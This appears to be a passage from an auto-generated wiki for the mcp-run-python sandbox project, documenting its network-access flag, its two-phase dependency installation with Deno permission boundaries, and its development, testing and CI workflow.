The CLI does not currently expose `allow_networking` as a command-line flag. When using CLI modes, networking is always enabled (default value `True`). To disable networking via CLI, you would need to modify the code or use the Python API.

Sources: [mcp_run_python/_cli.py]() (not shown in provided files, but inferred from architecture)

### Implementation Details

```mermaid
graph LR
    AllowNetworkingTrue["allow_networking=True"]
    AllowNetworkingFalse["allow_networking=False"]
    
    DenoRunArgs["_deno_run_args()"]
    
    ArgsList1["args = ['run', '--allow-net', ...]"]
    ArgsList2["args = ['run', ...]"]
    
    DenoProcess1["Deno process with<br/>network access"]
    DenoProcess2["Deno process without<br/>network access"]
    
    AllowNetworkingTrue --> DenoRunArgs
    AllowNetworkingFalse --> DenoRunArgs
    
    DenoRunArgs -->|if allow_networking| ArgsList1
    DenoRunArgs -->|if not allow_networking| ArgsList2
    
    ArgsList1 --> DenoProcess1
    ArgsList2 --> DenoProcess2
```

The logic in `_deno_run_args` conditionally adds the `--allow-net` flag:

```python
def _deno_run_args(
    mode: Mode,
    *,
    allow_networking: bool = True,
    ...
) -> list[str]:
    args = ['run']
    if allow_networking:
        args += ['--allow-net']  # Only added when True
    args += [
        '--allow-read=./node_modules',
        '--node-modules-dir=auto',
        'src/main.ts',
        mode,
        ...
    ]
    return args
```

Sources: [mcp_run_python/main.py:180-205]()

## Network Error Behavior

When `allow_networking=False`, network requests fail with Deno permission errors:

### Error Example

```python
# User code attempting network access
import httpx
async with httpx.AsyncClient() as client:
    await client.get('http://localhost')
```

### Error Response

```
httpx.ConnectError: Requires net access to "localhost:80", run again with the --allow-net flag
```

The error originates from Deno's permission check, passes through Pyodide's WASM boundary, and surfaces as a Python exception in the user's code. The execution result has `status='run-error'` with the full traceback in the `error` field.

Sources: [tests/test_sandbox.py:213-225]()

## Security Implications

### Protection Scope

Network access control provides limited security benefits:

| Threat | Protected? | Notes |
|--------|------------|-------|
| Exfiltrating data via HTTP | ✅ Yes | Blocked when `allow_networking=False` |
| DNS resolution | ✅ Yes | Blocked by `--allow-net` |
| Loading remote Python code | ✅ Yes | Cannot import from URLs |
| WebSocket connections | ✅ Yes | Requires network permission |
| JavaScript execution via `js` module | ❌ No | Can bypass Deno permissions (see [Security Model](#7.1)) |
| File system access | Partial | Limited to node_modules directory |

### Important Limitations

**Network access control does NOT provide complete isolation:**

1. **JavaScript Bypass**: Pyodide's `js` module allows executing JavaScript code that can access browser/Deno APIs directly, potentially bypassing permission checks
2. **Memory Exhaustion**: Network restrictions don't prevent CPU/memory-based attacks
3. **Dependency Phase**: Packages installed during Phase 1 have network access and could contain malicious code

The `allow_networking` parameter is a **convenience feature** for preventing accidental network access, not a robust security boundary. For security-critical applications, see [Security Model and Known Limitations](#7.1) for why this project was retired.

Sources: [mcp_run_python/main.py:98-99](), [README.md]() (security notice, not shown but referenced in overview)

## Testing Network Access Control

The test suite verifies network restriction behavior:

```mermaid
graph TB
    TestSetup["Test Setup:<br/>code_sandbox(dependencies=['httpx'],<br/>allow_networking=False)"]
    
    EvalCode["sandbox.eval(code)<br/>with httpx.AsyncClient()"]
    
    DenoCheck["Deno Permission Check"]
    
    PermissionDenied["Deno.PermissionDenied"]
    
    PyodideError["Pyodide raises exception"]
    
    PythonError["result['status'] = 'run-error'<br/>result['error'] contains<br/>httpx.ConnectError message"]
    
    TestSetup --> EvalCode
    EvalCode --> DenoCheck
    DenoCheck --> PermissionDenied
    PermissionDenied --> PyodideError
    PyodideError --> PythonError
```

The test at [tests/test_sandbox.py:213-225]() validates:

1. Dependencies can be installed (networking enabled in Phase 1)
2. Code execution fails with expected error message
3. Error message explicitly mentions `--allow-net` flag
4. Error is returned as `status='run-error'` with traceback

Sources: [tests/test_sandbox.py:213-225]()

## Configuration Summary

### Default Behavior

- **Dependencies**: Always allow network (hardcoded)
- **Execution**: Allow network (default `allow_networking=True`)

### Restrictive Configuration

```python
# Python API
async with code_sandbox(allow_networking=False) as sandbox:
    await sandbox.eval(code)

# Or via prepare_deno_env
with prepare_deno_env('stdio', allow_networking=False) as env:
    subprocess.run(('deno', *env.args), cwd=env.cwd)
```

### When to Disable Networking

Consider `allow_networking=False` when:

- Running untrusted code snippets
- Preventing data exfiltration (with caveats above)
- Testing code that should work offline
- Reducing attack surface (as defense-in-depth, not primary security)

**Do not rely on this for security-critical isolation** due to the JavaScript bypass vulnerability and other limitations documented in [Security Model and Known Limitations](#7.1).

Sources: [mcp_run_python/main.py:22-68](), [mcp_run_python/code_sandbox.py]() (not shown but referenced)

---

# Page: Dependency Installation Security

# Dependency Installation Security

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [build/prepare_env.py](build/prepare_env.py)
- [mcp_run_python/main.py](mcp_run_python/main.py)

</details>



This page documents the two-phase dependency installation architecture that ensures malicious Python code cannot tamper with installed packages or write arbitrary files. This separation is a critical security boundary in the system.

For general security limitations and vulnerabilities, see [Security Model and Known Limitations](#7.1). For details on the Pyodide sandbox itself, see [Pyodide/WebAssembly Sandbox](#7.2). For higher-level environment preparation concepts, see [Environment Preparation](#6.1).

## Purpose and Security Rationale

The system must install Python packages (via micropip) before executing untrusted code, but cannot allow that untrusted code to modify the installed packages or write to the filesystem. The solution is a two-subprocess architecture where:

1. **Installation subprocess**: Runs with write permissions to install dependencies
2. **Execution subprocess**: Runs with read-only permissions to execute untrusted code

This prevents malicious code from:
- Replacing legitimate packages with backdoored versions
- Modifying package code to alter behavior for subsequent executions
- Writing arbitrary files to the filesystem
- Persisting malicious code across invocations

**Sources**: [README.md:181-189](), [mcp_run_python/main.py:76-136]()

## Two-Phase Architecture

```mermaid
sequenceDiagram
    participant Client as "Python Layer<br/>(prepare_deno_env)"
    participant Install as "Deno Process 1<br/>(noop mode)"
    participant Execute as "Deno Process 2<br/>(stdio/http mode)"
    participant FS as "File System<br/>(node_modules)"
    
    Note over Client,FS: Phase 1: Dependency Installation
    
    Client->>Client: "Create temp directory"
    Client->>Client: "Copy deno/ to temp dir"
    
    rect rgb(240, 240, 240)
        Note over Install: Permissions:<br/>--allow-write=./node_modules<br/>--allow-read=./node_modules<br/>--allow-net
        Client->>Install: "spawn: deno run ... noop --deps=pkg1,pkg2"
        Install->>Install: "Load Pyodide"
        Install->>Install: "Run prepare_env.py"
        Install->>Install: "micropip.install([pkg1, pkg2])"
        Install->>FS: "WRITE wheels to node_modules"
        FS-->>Install: "packages installed"
        Install-->>Client: "exit code 0"
    end
    
    Note over Client,FS: Phase 2: Code Execution
    
    rect rgb(240, 240, 240)
        Note over Execute: Permissions:<br/>--allow-read=./node_modules<br/>--allow-net (optional)<br/>NO WRITE PERMISSION
        Client->>Execute: "spawn: deno run ... {mode} --return-mode=xml"
        Execute->>FS: "READ packages from node_modules"
        FS-->>Execute: "packages loaded"
        
        loop "For each code execution request"
            Execute->>Execute: "runPythonAsync(untrusted_code)"
            Note over Execute: "Code CANNOT write to FS"
            Execute-->>Client: "return results"
        end
    end
    
    Client->>Execute: "terminate subprocess"
    Client->>FS: "delete temp directory"
```

**Diagram: Two-Phase Dependency Installation with Permission Boundaries**

This architecture ensures a clear security boundary: by the time untrusted code executes, the subprocess has no write permissions, making filesystem tampering impossible.

**Sources**: [mcp_run_python/main.py:76-136](), [mcp_run_python/main.py:165-177](), [mcp_run_python/main.py:180-205]()

## Phase 1: Dependency Installation Process

The first phase runs a dedicated Deno subprocess solely to install dependencies. This subprocess has write access to `node_modules` but never executes untrusted code.

### Installation Arguments

```mermaid
graph LR
    subgraph "prepare_deno_env()"
        Args["_deno_install_args()"]
    end
    
    subgraph "Deno Permissions"
        Net["--allow-net<br/>(download packages)"]
        Read["--allow-read=./node_modules<br/>(read existing packages)"]
        Write["--allow-write=./node_modules<br/>(install packages)"]
    end
    
    subgraph "Command Structure"
        Run["deno run"]
        NodeModules["--node-modules-dir=auto"]
        Main["src/main.ts"]
        Mode["noop"]
        Deps["--deps=pkg1,pkg2,pkg3"]
    end
    
    Args --> Net
    Args --> Read
    Args --> Write
    Args --> Run
    Args --> NodeModules
    Args --> Main
    Args --> Mode
    Args --> Deps
    
    Mode --> NoExecution["No code execution<br/>Just install & exit"]
```

**Diagram: Phase 1 Installation Arguments and Permissions**

The `_deno_install_args()` function constructs these arguments:

| Argument | Purpose | Security Implication |
|----------|---------|---------------------|
| `--allow-net` | Download packages from PyPI | Required for micropip |
| `--allow-read=./node_modules` | Read existing packages | Scoped to specific directory |
| `--allow-write=./node_modules` | Write package wheels | **Critical**: Scoped to prevent arbitrary file writes |
| `--node-modules-dir=auto` | Enable Deno's node_modules | Required for package caching |
| `noop` mode | Special mode that only installs dependencies | Prevents any code execution during installation |
| `--deps=...` | Comma-separated dependency list | Passed to `prepare_env.py` |

**Sources**: [mcp_run_python/main.py:165-177](), [mcp_run_python/main.py:111-124]()

### Installation Execution Flow

The installation subprocess executes the following sequence:

1. **Subprocess Spawn**: Python layer spawns Deno process with `subprocess.Popen` [mcp_run_python/main.py:112]()
2. **Output Streaming**: Stdout/stderr are piped and processed line-by-line [mcp_run_python/main.py:113-121]()
3. **Log Handling**: Lines are parsed as `level|message` and forwarded to `deps_log_handler` if provided [mcp_run_python/main.py:118-120]()
4. **Error Detection**: Non-zero exit code raises `RuntimeError` with captured output [mcp_run_python/main.py:123-124]()

```mermaid
graph TB
    Spawn["subprocess.Popen()<br/>deno run ... noop"]
    
    subgraph "Inside Deno Process"
        LoadPy["Load Pyodide<br/>(WebAssembly)"]
        PrepEnv["Execute prepare_env.py"]
        Micropip["micropip.install(dependencies)"]
        Wheels["Download & write .whl files<br/>to node_modules/"]
    end
    
    subgraph "Python Layer Monitoring"
        Pipe["Pipe stdout/stderr"]
        Parse["Parse log lines:<br/>level|message"]
        Handler["Call deps_log_handler<br/>(if provided)"]
        Wait["Wait for exit code"]
    end
    
    Spawn --> LoadPy
    Spawn --> Pipe
    LoadPy --> PrepEnv
    PrepEnv --> Micropip
    Micropip --> Wheels
    
    Pipe --> Parse
    Parse --> Handler
    Wheels --> Wait
    
    Wait --> CheckCode{"Exit code == 0?"}
    CheckCode -->|Yes| Complete["Return DenoEnv"]
    CheckCode -->|No| Error["Raise RuntimeError"]
```

**Diagram: Installation Subprocess Execution and Monitoring**

**Sources**: [mcp_run_python/main.py:111-124]()

## Phase 2: Execution with Read-Only Access

After dependencies are installed, the second phase spawns a new Deno subprocess with **no write permissions**. This subprocess handles all code execution requests.

### Execution Arguments

```mermaid
graph LR
    subgraph "_deno_run_args()"
        Args["Build argument list"]
    end
    
    subgraph "Conditional Permissions"
        NetCheck{"allow_networking?"}
        NetCheck -->|True| Net["--allow-net"]
        NetCheck -->|False| NoNet["(no network access)"]
    end
    
    subgraph "Required Permissions"
        ReadOnly["--allow-read=./node_modules<br/>(READ ONLY)"]
    end
    
    subgraph "Command Structure"
        Run["deno run"]
        Main["src/main.ts"]
        Mode["stdio | streamable_http | ..."]
        ReturnMode["--return-mode=xml|json"]
        Deps["--deps=pkg1,pkg2"]
    end
    
    Args --> NetCheck
    Args --> ReadOnly
    Args --> Run
    Args --> Main
    Args --> Mode
    Args --> ReturnMode
    Args --> Deps
```

**Diagram: Phase 2 Execution Arguments (No Write Permission)**

The critical security difference from Phase 1:

| Argument | Phase 1 (Install) | Phase 2 (Execute) | Security Impact |
|----------|-------------------|-------------------|-----------------|
| `--allow-write` | `./node_modules` | **OMITTED** | Untrusted code cannot modify filesystem |
| `--allow-read` | `./node_modules` | `./node_modules` | Can read installed packages but nothing else |
| `--allow-net` | Always enabled | Configurable via `allow_networking` flag | Can be disabled for full network isolation |
| Mode | `noop` | `stdio`, `streamable_http`, etc. | Execution modes handle untrusted code |

**Sources**: [mcp_run_python/main.py:180-205](), [mcp_run_python/main.py:188-205]()

### Permission Comparison Table

```mermaid
graph TB
    subgraph "Phase 1: Installation Process"
        P1Net["✓ --allow-net"]
        P1Read["✓ --allow-read=./node_modules"]
        P1Write["✓ --allow-write=./node_modules"]
        P1Code["✗ No untrusted code execution"]
        
        P1Net -.-> P1Boundary
        P1Read -.-> P1Boundary
        P1Write -.-> P1Boundary
        P1Code -.-> P1Boundary
    end
    
    P1Boundary["Security Boundary:<br/>Process Termination"]
    
    subgraph "Phase 2: Execution Process"
        P2Net["? --allow-net (configurable)"]
        P2Read["✓ --allow-read=./node_modules"]
        P2Write["✗ NO write permission"]
        P2Code["✓ Executes untrusted code"]
        
        P2Boundary -.-> P2Net
        P2Boundary -.-> P2Read
        P2Boundary -.-> P2Write
        P2Boundary -.-> P2Code
    end
    
    style P1Write fill:#ffcccc
    style P2Write fill:#ccffcc
    style P1Code fill:#ccffcc
    style P2Code fill:#ffcccc
```

**Diagram: Permission Boundaries Between Phases**

The subprocess termination between phases is the security boundary. The execution process has **no way** to acquire write permissions—it would need to be passed at startup, which never happens.

**Sources**: [mcp_run_python/main.py:165-177](), [mcp_run_python/main.py:180-205]()

## The prepare_env.py Script

The `prepare_env.py` script executes inside Pyodide during Phase 1 to perform the actual package installation. It is embedded in the Deno TypeScript code via the build process.

### Script Structure and Execution

```mermaid
graph TB
    subgraph "prepare_env.py Functions"
        PrepEnv["prepare_env(dependencies)<br/>async function"]
        AddExtra["_add_extra_dependencies()<br/>workaround function"]
        MicropipLog["_micropip_logging()<br/>context manager"]
        DumpJSON["dump_json()<br/>serialization helper"]
    end
    
    subgraph "Execution Flow"
        Entry["Called from Deno<br/>(runCode.ts)"]
        SetLimit["sys.setrecursionlimit(400)"]
        CheckDeps{"dependencies?"}
        AddDeps["Call _add_extra_dependencies()"]
        SetupLog["Enter _micropip_logging()"]
        Install["micropip.install(deps, keep_going=True)"]
        Invalidate["importlib.invalidate_caches()"]
        
        Entry --> PrepEnv
        PrepEnv --> SetLimit
        SetLimit --> CheckDeps
        CheckDeps -->|Yes| AddDeps
        AddDeps --> SetupLog
        SetupLog --> Install
        Install --> Invalidate
        CheckDeps -->|No| ReturnSuccess
        Invalidate --> ReturnSuccess["Return Success"]
        
        Install -->|Exception| CaptureErr["Capture logs + traceback"]
        CaptureErr --> ReturnError["Return Error"]
    end
    
    subgraph "micropip Interaction"
        Install --> PyPI["Download from PyPI"]
        PyPI --> Wheels["Install .whl files"]
        Wheels --> NodeMods["Write to node_modules/"]
    end
```

**Diagram: prepare_env.py Execution Flow**

**Sources**: [build/prepare_env.py:34-49]()

### Key Functions

#### prepare_env()

The main entry point called from Deno:

```python
async def prepare_env(dependencies: list[str] | None) -> Success | Error
```

**Responsibilities**:
- Set recursion limit to 400 (Pyodide constraint) [build/prepare_env.py:35]()
- Add extra dependencies via `_add_extra_dependencies()` [build/prepare_env.py:38]()
- Install packages using `micropip.install()` with `keep_going=True` [build/prepare_env.py:42]()
- Invalidate import caches after installation [build/prepare_env.py:43]()
- Return `Success` or `Error` dataclass [build/prepare_env.py:49](), [build/prepare_env.py:47]()

**Sources**: [build/prepare_env.py:34-49]()

#### _micropip_logging()

A context manager that captures micropip's logging output to a file:

```python
@contextmanager
def _micropip_logging() -> Iterator[str]
```

**Implementation**:
- Sets up micropip logging [build/prepare_env.py:106]()
- Creates `FileHandler` writing to `micropip.log` [build/prepare_env.py:111-114]()
- Yields filename for error capture [build/prepare_env.py:117]()
- Cleans up handler on exit [build/prepare_env.py:119]()

This allows the system to capture detailed installation logs and include them in error messages.

**Sources**: [build/prepare_env.py:102-119]()

## Extra Dependencies Workaround

Micropip does not always resolve transitive dependencies correctly. The `_add_extra_dependencies()` function works around known issues.

```mermaid
graph LR
    subgraph "Input Dependencies"
        Input["User-specified:<br/>['logfire', 'pydantic_ai']"]
    end
    
    subgraph "_add_extra_dependencies()"
        Scan["Scan each dependency"]
        
        Check1{"Starts with<br/>logfire or rich?"}
        Check2{"Starts with<br/>fastapi, httpx,<br/>or pydantic_ai?"}
        Check3{"Starts with<br/>pydantic_ai?"}
        
        Scan --> Check1
        Scan --> Check2
        Scan --> Check3
        
        Check1 -->|Yes| Add1["Add 'pygments'"]
        Check2 -->|Yes| Add2["Add 'ssl'"]
        Check3 -->|Yes| Add3["Add 'typing_extensions>=4.12'"]
    end
    
    subgraph "Output Dependencies"
        Output["Enhanced list:<br/>['logfire', 'pydantic_ai',<br/>'pygments', 'ssl', 'typing_extensions>=4.12']"]
    end
    
    Input --> Scan
    Add1 --> Output
    Add2 --> Output
    Add3 --> Output
```

**Diagram: Extra Dependencies Resolution Logic**

### Workaround Rules

| If user specifies... | Then add... | Reason |
|---------------------|-------------|--------|
| `logfire` or `rich` | `pygments` | Rich syntax highlighting requires pygments [build/prepare_env.py:88-89]() |
| `fastapi`, `httpx`, or `pydantic_ai` | `ssl` | SSL support for HTTPS connections [build/prepare_env.py:90-91]() |
| `pydantic_ai` | `typing_extensions>=4.12` | Requires recent typing extensions [build/prepare_env.py:93-94]() |

The function stops after finding 3 extras to avoid excessive scanning [build/prepare_env.py:96-97]().

**Sources**: [build/prepare_env.py:77-99]()

## Security Guarantees and Limitations

### What This Architecture Prevents

✅ **Filesystem tampering**: Untrusted code cannot write to `node_modules` or any other directory

✅ **Package replacement attacks**: Installed packages are immutable during execution phase

✅ **Persistent backdoors**: Each execution subprocess is isolated; no state persists

✅ **Directory traversal**: Deno permissions are scoped to `./node_modules` only

### What This Architecture Does NOT Prevent

❌ **JavaScript execution**: Pyodide code can call JavaScript, bypassing all permissions (see [Security Model and Known Limitations](#7.1))

❌ **Memory exhaustion**: Deno has no memory limits; malicious code can OOM the system

❌ **Runtime tainting**: Malicious code can modify the Pyodide runtime for the current process

❌ **Network abuse**: If `allow_networking=True`, code has unrestricted network access

**Important**: The two-phase architecture only prevents **filesystem writes**. It does not address the fundamental Pyodide security limitations that led to project retirement. See README.md notice for details.

**Sources**: [README.md:19-35](), [mcp_run_python/main.py:29](), [mcp_run_python/main.py:98-99]()

## Error Handling

Installation errors are captured and surfaced to the caller:

```mermaid
graph TB
    Install["micropip.install()"]
    Install -->|Success| Success["Return Success dataclass"]
    Install -->|Exception| Catch["Catch exception"]
    
    Catch --> ReadLog["Read micropip.log"]
    ReadLog --> Format["Format error:<br/>logs + traceback"]
    Format --> Return["Return Error dataclass"]
    
    subgraph "Python Layer"
        Wait["p.wait()"]
        Wait --> Check{"returncode == 0?"}
        Check -->|Yes| Yield["Yield DenoEnv"]
        Check -->|No| Raise["Raise RuntimeError<br/>with stdout"]
    end
    
    Return -.-> Wait
```

**Diagram: Installation Error Handling Flow**

### Error Propagation

1. **Inside Pyodide**: `prepare_env()` catches exceptions, reads `micropip.log`, and returns `Error` dataclass [build/prepare_env.py:44-47]()

2. **Deno Process**: Returns non-zero exit code if installation fails

3. **Python Layer**: Captures stdout/stderr, checks exit code, raises `RuntimeError` with full output [mcp_run_python/main.py:123-124]()

This ensures installation failures are:
- Logged with full micropip diagnostics
- Propagated to the caller with context
- Prevent the execution phase from starting

**Sources**: [build/prepare_env.py:40-47](), [mcp_run_python/main.py:123-124]()

## Dependency Pre-Declaration Requirement

Dependencies **must** be declared when creating the environment via:
- `prepare_deno_env(dependencies=[...])` [mcp_run_python/main.py:81]()
- `code_sandbox(dependencies=[...])` 
- CLI `--deps` flag

**Rationale**: The two-phase architecture requires knowing dependencies upfront. The installation subprocess terminates before code execution begins, so dynamic `import` statements in untrusted code cannot trigger installations.

**Consequence**: Code that imports undeclared packages will fail with `ModuleNotFoundError`.

**Sources**: [README.md:189](), [mcp_run_python/main.py:81](), [mcp_run_python/main.py:176]()

---

# Page: Development Guide

# Development Guide

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.github/workflows/ci.yml](.github/workflows/ci.yml)
- [.gitignore](.gitignore)
- [.pre-commit-config.yaml](.pre-commit-config.yaml)
- [Makefile](Makefile)
- [build/build.py](build/build.py)

</details>



This page guides contributors through the development workflow for `mcp-run-python`, covering setup, build processes, testing, and quality assurance tooling. For architectural concepts and system design, see [Architecture](#5). For API implementation details, see [Core Components](#6).

## Development Environment Setup

The project requires three core tools:

| Tool | Purpose | Installation Check |
|------|---------|-------------------|
| **uv** | Python package management and task execution | `uv --version` |
| **deno** | TypeScript runtime and tooling | `deno --version` |
| **pre-commit** | Git hook framework for automated quality checks | `pre-commit -V` |

The `make install` target orchestrates the complete setup:

```bash
uv sync --frozen          # Install Python dependencies
pre-commit install --install-hooks  # Install git hooks
```

Sources: [Makefile:4-18]()

### Dependency Management

Python dependencies are managed via `pyproject.toml` with `uv` as the package manager. The project uses a frozen lockfile strategy (`UV_FROZEN=1` in CI) to ensure reproducible builds across environments.

TypeScript dependencies are managed through Deno's `deno.jsonc` with a `deno.lock` file for version pinning.

Sources: [.github/workflows/ci.yml:13]()

## Development Workflow

```mermaid
graph TB
    subgraph "Developer Actions"
        Edit["Edit Python/TypeScript files"]
        RunMake["make all"]
    end
    
    subgraph "Automated Checks"
        Build["make build<br/>build.py"]
        Format["make format<br/>ruff, deno fmt"]
        Typecheck["make typecheck<br/>basedpyright, deno check"]
        Test["make test<br/>pytest + coverage"]
    end
    
    subgraph "Pre-commit Hooks"
        PreCommit["pre-commit run"]
        FormatHook["format-ts, format-py"]
        LintHook["lint-ts, lint-py"]
        TypecheckHook["typecheck-ts, typecheck-py"]
    end
    
    subgraph "CI Pipeline"
        LintJob["lint job"]
        TestJob["test job (matrix)"]
        CoverageJob["coverage job"]
        ReleaseJob["release job"]
    end
    
    Edit --> RunMake
    RunMake --> Build
    Build --> Format
    Format --> Typecheck
    Typecheck --> Test
    
    Edit --> PreCommit
    PreCommit --> FormatHook
    FormatHook --> LintHook
    LintHook --> TypecheckHook
    
    PreCommit -.blocks commit.-> LintJob
    Test -.pushes to.-> TestJob
    TestJob --> CoverageJob
    CoverageJob --> ReleaseJob
```

**Diagram: Development Workflow and Quality Gates**

The standard development cycle:

1. **Edit code** - Modify Python or TypeScript files
2. **Run `make all`** - Executes format → typecheck → test pipeline
3. **Commit** - Pre-commit hooks run automatically, blocking commits that fail checks
4. **Push** - CI validates changes on multiple Python versions

Sources: [Makefile:64-65](), [.pre-commit-config.yaml:17-60]()

## Makefile Targets

The `Makefile` serves as the primary developer interface:

| Target | Command | Purpose |
|--------|---------|---------|
| `make install` | `uv sync`, `pre-commit install` | Initial setup |
| `make build` | `uv run build/build.py` | Generate `prepareEnvCode.ts` from `prepare_env.py` |
| `make format` | `ruff format`, `deno fmt` | Auto-format all code |
| `make lint` | `ruff check`, `deno lint` | Check for code issues |
| `make typecheck` | `basedpyright`, `deno check` | Validate type correctness |
| `make test` | `pytest`, `coverage` | Run test suite with coverage |
| `make all` | format + typecheck + test | Complete validation pipeline |

Sources: [Makefile:1-79]()

### Makefile Structure

```mermaid
graph LR
    subgraph "Utility Targets"
        CheckUV[".uv<br/>Check uv installed"]
        CheckDeno[".deno<br/>Check deno installed"]
        CheckPC[".pre-commit<br/>Check pre-commit installed"]
    end
    
    subgraph "Setup Targets"
        Install["install<br/>uv sync, pre-commit install"]
    end
    
    subgraph "Build Targets"
        Build["build<br/>uv run build/build.py"]
    end
    
    subgraph "Format Targets"
        FormatTS["format-ts<br/>deno task format"]
        FormatPy["format-py<br/>ruff format"]
        Format["format<br/>format-ts + format-py"]
    end
    
    subgraph "Lint Targets"
        LintTS["lint-ts<br/>deno task lint"]
        LintPy["lint-py<br/>ruff format --check, ruff check"]
        Lint["lint<br/>lint-ts + lint-py"]
    end
    
    subgraph "Typecheck Targets"
        TypecheckTS["typecheck-ts<br/>deno task typecheck"]
        TypecheckPy["typecheck-py<br/>basedpyright"]
        Typecheck["typecheck<br/>typecheck-ts + typecheck-py"]
    end
    
    subgraph "Test Targets"
        Test["test<br/>coverage run -m pytest"]
    end
    
    subgraph "Composite Targets"
        All["all<br/>format + typecheck + test"]
    end
    
    Install -.depends on.-> CheckUV
    Install -.depends on.-> CheckDeno
    Install -.depends on.-> CheckPC
    
    Format --> FormatTS
    Format --> FormatPy
    
    Lint --> LintTS
    Lint --> LintPy
    
    Typecheck --> TypecheckTS
    Typecheck --> TypecheckPy
    TypecheckTS -.depends on.-> Build
    
    Test -.depends on.-> Build
    
    All --> Format
    All --> Typecheck
    All --> Test
```

**Diagram: Makefile Target Dependency Graph**

Sources: [Makefile:1-79]()

## Build System

The build process converts Python code into TypeScript constants, enabling the Deno runtime to bootstrap Python environments without external file dependencies.

### Build Script Workflow

```mermaid
sequenceDiagram
    participant Dev as "Developer"
    participant Make as "Makefile"
    participant BuildPy as "build/build.py"
    participant SrcFile as "build/prepare_env.py"
    participant DstFile as "deno/src/prepareEnvCode.ts"
    
    Dev->>Make: make build
    Make->>BuildPy: uv run build/build.py
    BuildPy->>SrcFile: read_text()
    SrcFile-->>BuildPy: Python code string
    BuildPy->>BuildPy: Escape backslashes<br/>python_code.replace('\\', '\\\\')
    BuildPy->>DstFile: Write TS module export
    DstFile-->>BuildPy: Success
    BuildPy-->>Make: "Successfully built {dst}"
    Make-->>Dev: Build complete
```

**Diagram: Build Script Execution Flow**

The `build/build.py` script performs three operations:

1. **Read** `build/prepare_env.py` - Python script for installing packages in Pyodide
2. **Escape** backslashes for JavaScript string literals
3. **Write** `mcp_run_python/deno/src/prepareEnvCode.ts` - TypeScript module exporting the Python code as a string constant

Sources: [build/build.py:1-26]()

### Generated File

The generated `prepareEnvCode.ts` exports a single constant:

```typescript
// DO NOT EDIT THIS FILE DIRECTLY, INSTEAD RUN "make build"
export const preparePythonCode = `...escaped Python code...`
```

This file is excluded from version control via `.gitignore` and must be regenerated after any modification to `build/prepare_env.py`.

Sources: [.gitignore:16](), [build/build.py:19-21]()

## Testing Infrastructure

The test suite uses `pytest` with strict coverage requirements:

```bash
uv run coverage run -m pytest -v
uv run coverage report
```

### Coverage Requirements

| Metric | Requirement | Enforcement Point |
|--------|-------------|-------------------|
| Minimum coverage | **95%** | CI coverage job |
| Coverage storage | `coverage/.coverage.py{version}` | Per-Python-version files |
| Combined coverage | `uvx coverage combine coverage` | Merges all version runs |

Sources: [Makefile:59-62](), [.github/workflows/ci.yml:59-82]()

### Test Execution Flow

```mermaid
graph TB
    subgraph "Local Testing"
        LocalTest["pytest -v<br/>Single Python version"]
        LocalCoverage["coverage report<br/>Immediate feedback"]
    end
    
    subgraph "CI Test Matrix"
        TestPy310["test py3.10"]
        TestPy311["test py3.11"]
        TestPy312["test py3.12"]
        TestPy313["test py3.13"]
        TestPy314["test py3.14"]
    end
    
    subgraph "Coverage Collection"
        Upload310["Upload .coverage.py3.10"]
        Upload311["Upload .coverage.py3.11"]
        Upload312["Upload .coverage.py3.12"]
        Upload313["Upload .coverage.py3.13"]
        Upload314["Upload .coverage.py3.14"]
    end
    
    subgraph "Coverage Job"
        Download["Download all artifacts"]
        Combine["coverage combine"]
        Report["coverage report --fail-under 95"]
    end
    
    LocalTest --> LocalCoverage
    
    TestPy310 --> Upload310
    TestPy311 --> Upload311
    TestPy312 --> Upload312
    TestPy313 --> Upload313
    TestPy314 --> Upload314
    
    Upload310 --> Download
    Upload311 --> Download
    Upload312 --> Download
    Upload313 --> Download
    Upload314 --> Download
    
    Download --> Combine
    Combine --> Report
```

**Diagram: Test and Coverage Pipeline**

Sources: [.github/workflows/ci.yml:39-82]()

### Test Organization

Tests are located in the `tests/` directory. The test suite validates:

- Python API functionality (`code_sandbox`, `prepare_deno_env`)
- CLI behavior across transport modes
- MCP protocol integration
- Dependency installation and isolation
- Error handling and output formatting

Sources: [Makefile:59-62]()

## CI/CD Pipeline

GitHub Actions orchestrates the complete validation and release pipeline.

### CI Jobs Architecture

```mermaid
graph TB
    subgraph "Trigger Events"
        Push["push to main"]
        PullRequest["pull_request"]
        Tag["push tag"]
    end
    
    subgraph "Parallel Jobs"
        LintJob["lint<br/>pre-commit run --all-files"]
        TestJob["test<br/>Python 3.10-3.14 matrix"]
    end
    
    subgraph "Sequential Jobs"
        CoverageJob["coverage<br/>Combine + validate 95%"]
        CheckJob["check<br/>alls-green validation"]
        ReleaseJob["release<br/>uv build + publish"]
    end
    
    Push --> LintJob
    Push --> TestJob
    PullRequest --> LintJob
    PullRequest --> TestJob
    Tag --> LintJob
    Tag --> TestJob
    
    LintJob --> CheckJob
    TestJob --> CoverageJob
    CoverageJob --> CheckJob
    
    CheckJob -.on tag.-> ReleaseJob
```

**Diagram: CI/CD Job Dependency Graph**

Sources: [.github/workflows/ci.yml:1-120]()

### Environment Configuration

Global CI environment variables:

```yaml
COLUMNS: 150          # Terminal width for formatted output
UV_PYTHON: 3.13       # Default Python version
UV_FROZEN: "1"        # Use frozen lockfile
```

Sources: [.github/workflows/ci.yml:10-13]()

### Job Definitions

#### Lint Job

```yaml
- uses: astral-sh/setup-uv@v6
- run: uv sync
- uses: denoland/setup-deno@v2
- uses: actions/cache@v4  # Cache pre-commit hooks
- run: uvx pre-commit run --all-files --verbose
```

Validates code formatting, linting, and type-checking for both Python and TypeScript. Uses pre-commit cache to speed up subsequent runs.

Sources: [.github/workflows/ci.yml:16-37]()

#### Test Job

Matrix strategy tests against five Python versions (3.10, 3.11, 3.12, 3.13, 3.14):

```yaml
strategy:
  matrix:
    python-version: ["3.10", "3.11", "3.12", "3.13", "3.14"]
env:
  UV_PYTHON: ${{ matrix.python-version }}
```

Each job:
1. Installs dependencies with `uv sync`
2. Runs `make test` with version-specific coverage file
3. Executes smoke test: `uv run mcp-run-python --deps numpy example`
4. Uploads coverage artifact

Sources: [.github/workflows/ci.yml:39-66]()

#### Coverage Job

Aggregates coverage from all Python versions and enforces 95% threshold:

```yaml
- uses: actions/download-artifact@v4  # Get all coverage files
- run: uvx coverage combine coverage
- run: uvx coverage report --fail-under 95
```

Sources: [.github/workflows/ci.yml:68-82]()

#### Release Job

Triggered only on tag pushes. Uses OIDC trusted publishing for secure PyPI uploads:

```yaml
if: success() && startsWith(github.ref, 'refs/tags/')
permissions:
  id-token: write
steps:
  - run: make build
  - run: uv build
